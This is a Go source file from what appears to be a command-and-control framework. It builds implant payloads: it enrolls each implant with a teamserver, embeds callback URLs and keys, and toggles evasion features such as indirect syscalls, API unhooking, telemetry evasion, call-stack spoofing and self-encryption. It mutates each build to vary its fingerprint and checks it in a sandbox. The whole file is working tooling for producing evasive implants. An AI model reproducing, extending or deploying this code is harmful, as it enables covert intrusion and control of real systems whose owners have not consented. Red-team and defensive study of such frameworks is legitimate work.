package buildfactory

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"net/url"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"time"

	"google.golang.org/protobuf/types/known/timestamppb"

	pb "github.com/cyberstrike/cyberstrike/gen/go/cyberstrike/v1"
	"github.com/cyberstrike/cyberstrike/internal/id"
	"github.com/cyberstrike/cyberstrike/internal/noisechan"
	"github.com/cyberstrike/cyberstrike/internal/provision"
	"github.com/cyberstrike/cyberstrike/internal/rustbuild"
	"github.com/cyberstrike/cyberstrike/internal/sandbox"
	"github.com/cyberstrike/cyberstrike/internal/shaping"
)

// Builder is the M5 coordinator. It talks to Teamserver through the
// ControlService gRPC client supplied by the caller.
type Builder struct {
	Client      pb.ControlServiceClient
	CargoBinary string
	Now         func() time.Time
}

func New(client pb.ControlServiceClient) *Builder {
	return &Builder{Client: client, Now: func() time.Time { return time.Now().UTC() }}
}

// Result is the structured outcome of one build request.
type Result struct {
	PayloadID       string     `json:"payload_id,omitempty"`
	ImplantUUID     string     `json:"implant_uuid,omitempty"`
	OutputPath      string     `json:"output_path,omitempty"`
	SHA256          string     `json:"sha256,omitempty"`
	Seed            int64      `json:"seed"`
	Attempts        int        `json:"attempts"`
	MutationSummary string     `json:"mutation_summary,omitempty"`
	Scorecard       *Scorecard `json:"scorecard,omitempty"`
	Spec            *Spec      `json:"spec,omitempty"`
}

type limitedBuffer struct {
	bytes.Buffer
	limit     int
	truncated bool
}

func (l *limitedBuffer) Write(p []byte) (int, error) {
	if l.limit <= 0 {
		l.limit = 512 << 10
	}
	remaining := l.limit - l.Len()
	if remaining <= 0 {
		l.truncated = true
		return len(p), nil
	}
	if len(p) > remaining {
		_, _ = l.Buffer.Write(p[:remaining])
		l.truncated = true
		return len(p), nil
	}
	return l.Buffer.Write(p)
}

func tail(s string, n int) string {
	s = strings.TrimSpace(s)
	if len(s) > n {
		return "…" + s[len(s)-n:]
	}
	return s
}

func mutationBytes(seed int64, size int) []byte {
	if size <= 0 {
		return nil
	}
	cur := sha256.Sum256([]byte("cyberstrike-mutation-v1:" + strconv.FormatInt(seed, 10)))
	out := make([]byte, 0, size)
	for len(out) < size {
		out = append(out, cur[:]...)
		cur = sha256.Sum256(cur[:])
	}
	return out[:size]
}

// rustMutationSummary mirrors the fingerprint embedded in the Rust Workhorse
// self-test output: L<level>/<hex(sha256(salt NUL level NUL "rust"))[:8]>.
func rustMutationSummary(level int, salt string) string {
	if level == 0 && salt == "" {
		return "L0"
	}
	h := sha256.New()
	h.Write([]byte(salt))
	h.Write([]byte{0})
	h.Write([]byte(strconv.Itoa(level)))
	h.Write([]byte{0})
	h.Write([]byte("rust"))
	return fmt.Sprintf("L%d/%s", level, hex.EncodeToString(h.Sum(nil)[:8]))
}

func (b *Builder) Build(ctx context.Context, spec Spec, outPath string) (*Result, error) {
	if err := spec.Normalize(); err != nil {
		return nil, err
	}
	if b.Client == nil {
		return nil, errors.New("buildfactory: nil control client")
	}
	if strings.TrimSpace(outPath) == "" {
		return nil, errors.New("buildfactory: output path required")
	}
	outAbs, err := filepath.Abs(outPath)
	if err != nil {
		return nil, err
	}
	var sourceRoot string
	if spec.Template.Name == "" {
		sourceRoot, err = spec.SourceRoot()
		if err != nil {
			return nil, err
		}
	} else if raw := strings.TrimSpace(spec.Source); raw != "" {
		if abs, absErr := filepath.Abs(raw); absErr == nil {
			sourceRoot = abs
		}
	}
	now := b.Now().UTC()
	info, err := b.Client.GetServerInfo(ctx, &pb.GetServerInfoRequest{})
	if err != nil {
		return nil, fmt.Errorf("buildfactory: get server info: %w", err)
	}
	listeners, err := b.Client.ListListeners(ctx, &pb.ListListenersRequest{})
	if err != nil {
		return nil, fmt.Errorf("buildfactory: list listeners: %w", err)
	}
	var listenerURL string
	for _, l := range listeners.GetListeners() {
		if l.GetListenerId() == spec.ListenerID {
			listenerURL = l.GetUrl()
			break
		}
	}
	if listenerURL == "" {
		return nil, fmt.Errorf("buildfactory: listener %q not found", spec.ListenerID)
	}
	serverURL := strings.TrimRight(listenerURL, "/")
	if strings.TrimSpace(spec.ServerURL) != "" {
		serverURL = strings.TrimRight(strings.TrimSpace(spec.ServerURL), "/")
	}
	var edgeConfig *provision.EdgeClientConfig
	var endpoints []provision.EndpointConfig
	if len(spec.EdgeURLs) > 0 {
		bundle, err := b.Client.GetEdgeBundle(ctx, &pb.GetEdgeBundleRequest{ListenerId: spec.ListenerID})
		if err != nil {
			return nil, fmt.Errorf("buildfactory: get edge bundle: %w", err)
		}
		if len(bundle.GetListenerGateKey()) != 32 {
			return nil, errors.New("buildfactory: listener has no edge gate key")
		}
		var profiles []provision.EdgeProfileConfig
		for _, p := range bundle.GetProfiles() {
			parsed, err := shaping.Parse([]byte(p.GetSpecJson()))
			if err != nil {
				return nil, fmt.Errorf("buildfactory: profile %s@%d invalid: %w", p.GetProfileId(), p.GetVersion(), err)
			}
			profiles = append(profiles, provision.EdgeProfileConfig{Version: p.GetVersion(), Spec: parsed})
		}
		if len(profiles) == 0 {
			return nil, errors.New("buildfactory: no active shaping profile for listener")
		}
		for i, raw := range spec.EdgeURLs {
			u, err := url.Parse(raw)
			if err != nil || u.Host == "" || (u.Scheme != "http" && u.Scheme != "https") {
				return nil, fmt.Errorf("buildfactory: invalid edge URL %q", raw)
			}
			endpoints = append(endpoints, provision.EndpointConfig{
				URL: strings.TrimRight(raw, "/"), Transport: "edge", Priority: uint32(i),
			})
		}
		edgeConfig = &provision.EdgeClientConfig{
			GateKey:  base64.StdEncoding.EncodeToString(bundle.GetListenerGateKey()),
			Profiles: profiles,
		}
		serverURL = endpoints[0].URL
	}

	staticKey, err := noisechan.GenerateStatic()
	if err != nil {
		return nil, err
	}
	implantUUID := id.New()
	keyID := id.Random(12)
	name := filepath.Base(outAbs)
	if _, err := b.Client.EnrollImplant(ctx, &pb.EnrollImplantRequest{
		ImplantUuid: implantUUID, KeyId: keyID, StaticPublicKey: staticKey.Public,
		ListenerId: spec.ListenerID, Name: name, ProfileJson: "{}",
	}); err != nil {
		return nil, fmt.Errorf("buildfactory: enroll implant key: %w", err)
	}
	buildSucceeded := false
	defer func() {
		if !buildSucceeded {
			_, _ = b.Client.RevokeImplant(context.Background(), &pb.RevokeImplantRequest{ImplantUuid: implantUUID})
		}
	}()
	killDate := now.Add(time.Duration(spec.KillDateHours) * time.Hour)
	cfg := provision.ImplantConfig{
		ListenerID: spec.ListenerID, ServerURL: serverURL,
		ImplantUUID: implantUUID, KeyID: keyID,
		PrivateKey:        base64.StdEncoding.EncodeToString(staticKey.Private),
		ServerPublicKey:   base64.StdEncoding.EncodeToString(info.GetServerPublicKey()),
		ServerKeyEpoch:    info.GetServerKeyEpoch(),
		ColdRootPublicKey: base64.StdEncoding.EncodeToString(info.GetColdRootPublicKey()),
		SleepSec:          spec.SleepSec, JitterPct: spec.JitterPct,
		CheckinDelaySec:  spec.CheckinDelaySec,
		DripDelayMs:      spec.DripDelayMs,
		EnvGuard:         spec.EnvGuard,
		IndirectSyscall:  spec.IndirectSyscall,
		TelemetryEvasion: spec.TelemetryEvasion,
		ApiUnhook:        spec.ApiUnhook,
		CallStackSpoof:   spec.CallStackSpoof,
		TextSelfEncrypt:  spec.TextSelfEncrypt,
		KillDateUnix:     killDate.Unix(),
		Endpoints:        endpoints, Edge: edgeConfig,
	}
	cfgBytes, err := provision.MarshalConfig(cfg)
	if err != nil {
		return nil, err
	}
	embedded := base64.StdEncoding.EncodeToString(cfgBytes)

	workRoot, err := os.MkdirTemp("", "cs-buildfactory-*")
	if err != nil {
		return nil, err
	}
	defer os.RemoveAll(workRoot)

	result := &Result{ImplantUUID: implantUUID, Spec: &spec}
	var lastScorecard *Scorecard
	var lastErr error
	maxAttempts := int(spec.Verification.MaxAttempts)
	for attempt := 1; attempt <= maxAttempts; attempt++ {
		if err := ctx.Err(); err != nil {
			return result, err
		}
		attemptStart := time.Now()
		attemptDir := filepath.Join(workRoot, fmt.Sprintf("attempt-%d", attempt))
		if err := os.MkdirAll(attemptDir, 0o700); err != nil {
			return result, err
		}
		seed := spec.Mutation.Seed + int64(attempt-1)
		var salt, summary string
		if spec.Template.Name != "" {
			summary = TemplateMutationSummary(spec.Template.Name, seed)
		} else {
			if spec.Mutation.Level >= 1 {
				salt = strconv.FormatInt(seed, 10)
			}
			summary = rustMutationSummary(spec.Mutation.Level, salt)
		}
		scorecard := &Scorecard{
			Target: spec.Target.GOOS + "/" + spec.Target.GOARCH,
			Seed:   seed, Attempt: attempt, MutationSummary: summary,
		}
		result.Attempts = attempt
		result.Seed = seed
		result.MutationSummary = summary
		tempOut := filepath.Join(attemptDir, "payload")
		if spec.Template.Name != "" {
			compiler, outTail, cerr := compileTemplate(ctx, spec, attemptDir, tempOut, seed, summary, embedded)
			if cerr != nil {
				detail := "native template compile failed"
				if ctx.Err() != nil {
					detail = "build canceled: " + ctx.Err().Error()
				}
				scorecard.Add(Check{ID: "build.compile", Status: "FAIL", Detail: detail,
					Evidence: map[string]any{"error": cerr.Error(), "compiler": compiler, "output_tail": outTail}})
				scorecard.Diagnostics = append(scorecard.Diagnostics, "build.compile: "+tail(outTail, 1200))
				scorecard.DurationMS = time.Since(attemptStart).Milliseconds()
				lastScorecard, lastErr = scorecard, fmt.Errorf("compile failed: %s", tail(outTail, 600))
				result.Scorecard = scorecard
				continue
			}
			scorecard.Add(Check{ID: "build.compile", Status: "PASS", Detail: "native " + spec.Template.Name + " template compiled"})
			scorecard.Add(Check{ID: "build.template", Status: "PASS", Detail: spec.Template.Name,
				Evidence: map[string]any{"compiler": compiler, "mutation": summary}})
		} else {
			if err := rustbuild.ValidateTarget(spec.Target.GOOS, spec.Target.GOARCH, spec.Target.Ghost, false, spec.Target.RustTarget); err != nil {
				scorecard.Add(Check{ID: "build.compile", Status: "FAIL", Detail: err.Error()})
				scorecard.DurationMS = time.Since(attemptStart).Milliseconds()
				lastScorecard, lastErr = scorecard, err
				result.Scorecard = scorecard
				continue
			}
			cargo := b.CargoBinary
			buildOut, buildErr := rustbuild.Build(ctx, rustbuild.Options{
				SourceRoot: sourceRoot, OutPath: tempOut, EmbeddedConfigB64: embedded,
				MutationSalt: salt, MutationLevel: uint32(spec.Mutation.Level), LabFault: spec.Mutation.LabFault,
				CargoBinary: cargo, Target: spec.Target.RustTarget, Ghost: spec.Target.Ghost, Offline: true,
			})
			if buildErr != nil {
				detail := "rust cargo build failed"
				if ctx.Err() != nil {
					detail = "build canceled: " + ctx.Err().Error()
				}
				scorecard.Add(Check{ID: "build.compile", Status: "FAIL", Detail: detail,
					Evidence: map[string]any{"error": buildErr.Error(), "output_tail": tail(buildOut, 2000)}})
				scorecard.Diagnostics = append(scorecard.Diagnostics, "build.compile: "+tail(buildOut, 1200))
				scorecard.DurationMS = time.Since(attemptStart).Milliseconds()
				lastScorecard, lastErr = scorecard, fmt.Errorf("compile failed: %s", tail(buildOut, 600))
				result.Scorecard = scorecard
				continue
			}
			scorecard.Add(Check{ID: "build.compile", Status: "PASS", Detail: "rust cargo build succeeded"})
			scorecard.Add(Check{ID: "build.implant_lang", Status: "PASS", Detail: "rust workhorse",
				Evidence: map[string]any{"implant_lang": "rust", "rust_target": spec.Target.RustTarget, "mutation": summary}})
		}

		data, err := os.ReadFile(tempOut)
		if err != nil {
			return result, err
		}
		sum := sha256.Sum256(data)
		shaHex := hex.EncodeToString(sum[:])
		scorecard.Checks = append(scorecard.Checks, RunPreflight(data, sourceRoot, spec)...)
		if scorecard.Failed() {
			for _, c := range scorecard.Checks {
				if c.Status == "FAIL" {
					scorecard.Diagnostics = append(scorecard.Diagnostics, c.ID+": "+c.Detail)
				}
			}
			scorecard.DurationMS = time.Since(attemptStart).Milliseconds()
			lastScorecard, lastErr = scorecard, errors.New("static preflight failed")
			result.Scorecard = scorecard
			continue
		}

		if runtime.GOOS == spec.Target.GOOS && runtime.GOARCH == spec.Target.GOARCH {
			res := sandbox.Run(ctx, sandbox.Options{
				Path: tempOut, Args: []string{"--self-test"}, Dir: attemptDir,
				Timeout:        time.Duration(spec.Verification.TimeoutSec) * time.Second,
				MaxOutputBytes: 256 << 10, NetworkIsolate: true,
				CPUSeconds:    uint64(spec.Verification.TimeoutSec) + 2,
				FileSizeBytes: 16 << 20, OpenFiles: 64, CoreLimitZero: true,
			})
			if !res.Passed() || !strings.Contains(string(res.Stdout), "self-test ok") {
				diag := res.Diagnostic()
				scorecard.Add(Check{ID: "verification.sandbox", Status: "FAIL", Detail: diag,
					Evidence: map[string]any{
						"exit_code": res.ExitCode, "signal": int(res.Signal), "timed_out": res.TimedOut,
						"duration_ms": res.Duration.Milliseconds(), "network_namespace": res.NetworkNS,
						"rlimits": res.RlimitsApplied, "stderr_tail": tail(string(res.Stderr), 1000),
						"stdout_tail": tail(string(res.Stdout), 500),
					}})
				scorecard.Diagnostics = append(scorecard.Diagnostics, "verification.sandbox: "+diag)
				scorecard.DurationMS = time.Since(attemptStart).Milliseconds()
				lastScorecard, lastErr = scorecard, errors.New("sandbox verification failed: "+diag)
				result.Scorecard = scorecard
				continue
			}
			if summary != "" && !strings.Contains(string(res.Stdout), "mutation="+summary) {
				scorecard.Add(Check{ID: "verification.sandbox", Status: "FAIL",
					Detail:   "self-test mutation fingerprint mismatch",
					Evidence: map[string]any{"expected_mutation": summary, "stdout_tail": tail(string(res.Stdout), 500)}})
				scorecard.Diagnostics = append(scorecard.Diagnostics, "verification.sandbox: mutation fingerprint mismatch")
				scorecard.DurationMS = time.Since(attemptStart).Milliseconds()
				lastScorecard, lastErr = scorecard, errors.New("sandbox mutation verification failed")
				result.Scorecard = scorecard
				continue
			}
			scorecard.Add(Check{ID: "verification.sandbox", Status: "PASS",
				Detail: fmt.Sprintf("self-test passed in %s", res.Duration.Round(time.Millisecond)),
				Evidence: map[string]any{
					"network_namespace": res.NetworkNS, "rlimits": res.RlimitsApplied,
					"mutation": summary, "duration_ms": res.Duration.Milliseconds(),
				}})
			bcheck := RunBehaviorCheck(res, spec.Verification, summary, spec.Template.Name)
			scorecard.Add(bcheck)
			if bcheck.Status == "FAIL" {
				scorecard.Diagnostics = append(scorecard.Diagnostics, "verification.behavior: "+bcheck.Detail)
			}
		} else {
			scorecard.Add(Check{ID: "verification.sandbox", Status: "SKIPPED",
				Detail: fmt.Sprintf("target %s/%s cannot execute on host %s/%s",
					spec.Target.GOOS, spec.Target.GOARCH, runtime.GOOS, runtime.GOARCH)})
		}
		if scorecard.Failed() {
			lastScorecard, lastErr = scorecard, errors.New("verification failed")
			result.Scorecard = scorecard
			continue
		}
		scorecard.Passed = true
		scorecard.DurationMS = time.Since(attemptStart).Milliseconds()
		result.Scorecard = scorecard

		if err := os.MkdirAll(filepath.Dir(outAbs), 0o700); err != nil {
			return result, err
		}
		tmpOut := outAbs + ".tmp"
		if err := os.WriteFile(tmpOut, data, 0o700); err != nil {
			return result, err
		}
		if err := os.Rename(tmpOut, outAbs); err != nil {
			_ = os.Remove(tmpOut)
			return result, err
		}
		buildSucceeded = true
		lineageSpec := spec
		lineageSpec.Mutation.Seed = seed
		specJSON, err := RawSpecJSON(lineageSpec, scorecard)
		if err != nil {
			return result, err
		}
		recorded, err := b.Client.RecordPayload(ctx, &pb.RecordPayloadRequest{
			ImplantUuid: implantUUID, ListenerId: spec.ListenerID, Name: name,
			Sha256: shaHex, BuildSpecJson: string(specJSON), KillDate: timestamppb.New(killDate),
		})
		if err != nil {
			_ = os.Remove(outAbs)
			// RecordPayload failed after artifact rename; revoke the freshly
			// enrolled implant identity as part of the failure rollback.
			_, _ = b.Client.RevokeImplant(context.Background(), &pb.RevokeImplantRequest{ImplantUuid: implantUUID})
			return result, fmt.Errorf("buildfactory: record payload lineage: %w", err)
		}
		result.PayloadID = recorded.GetPayload().GetPayloadId()
		result.OutputPath = outAbs
		result.SHA256 = shaHex
		return result, nil
	}
	if lastScorecard != nil {
		result.Scorecard = lastScorecard
	}
	if lastErr == nil {
		lastErr = errors.New("build failed")
	}
	return result, fmt.Errorf("buildfactory: %v (attempts=%d, diagnostics: %s)", lastErr, result.Attempts,
		strings.Join(func() []string {
			if result.Scorecard != nil {
				return result.Scorecard.Diagnostics
			}
			return nil
		}(), "; "))
}
